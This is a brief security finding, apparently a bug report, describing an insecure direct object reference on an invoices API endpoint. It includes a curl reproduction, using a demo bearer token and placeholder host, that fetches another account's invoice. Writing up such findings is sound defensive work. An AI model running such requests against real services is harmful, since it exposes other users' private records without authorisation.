# IDOR: GET /api/invoices/{id}

curl -sS --compressed -H 'Authorization: Bearer ldg_demo_adaeze_7f3k9q' -H 'Accept: application/json' 'https://{{DEMO_HOST}}/t/{{TENANT}}/api/invoices/1042'

Returns 200 with another account's invoice. Expected 404/403.
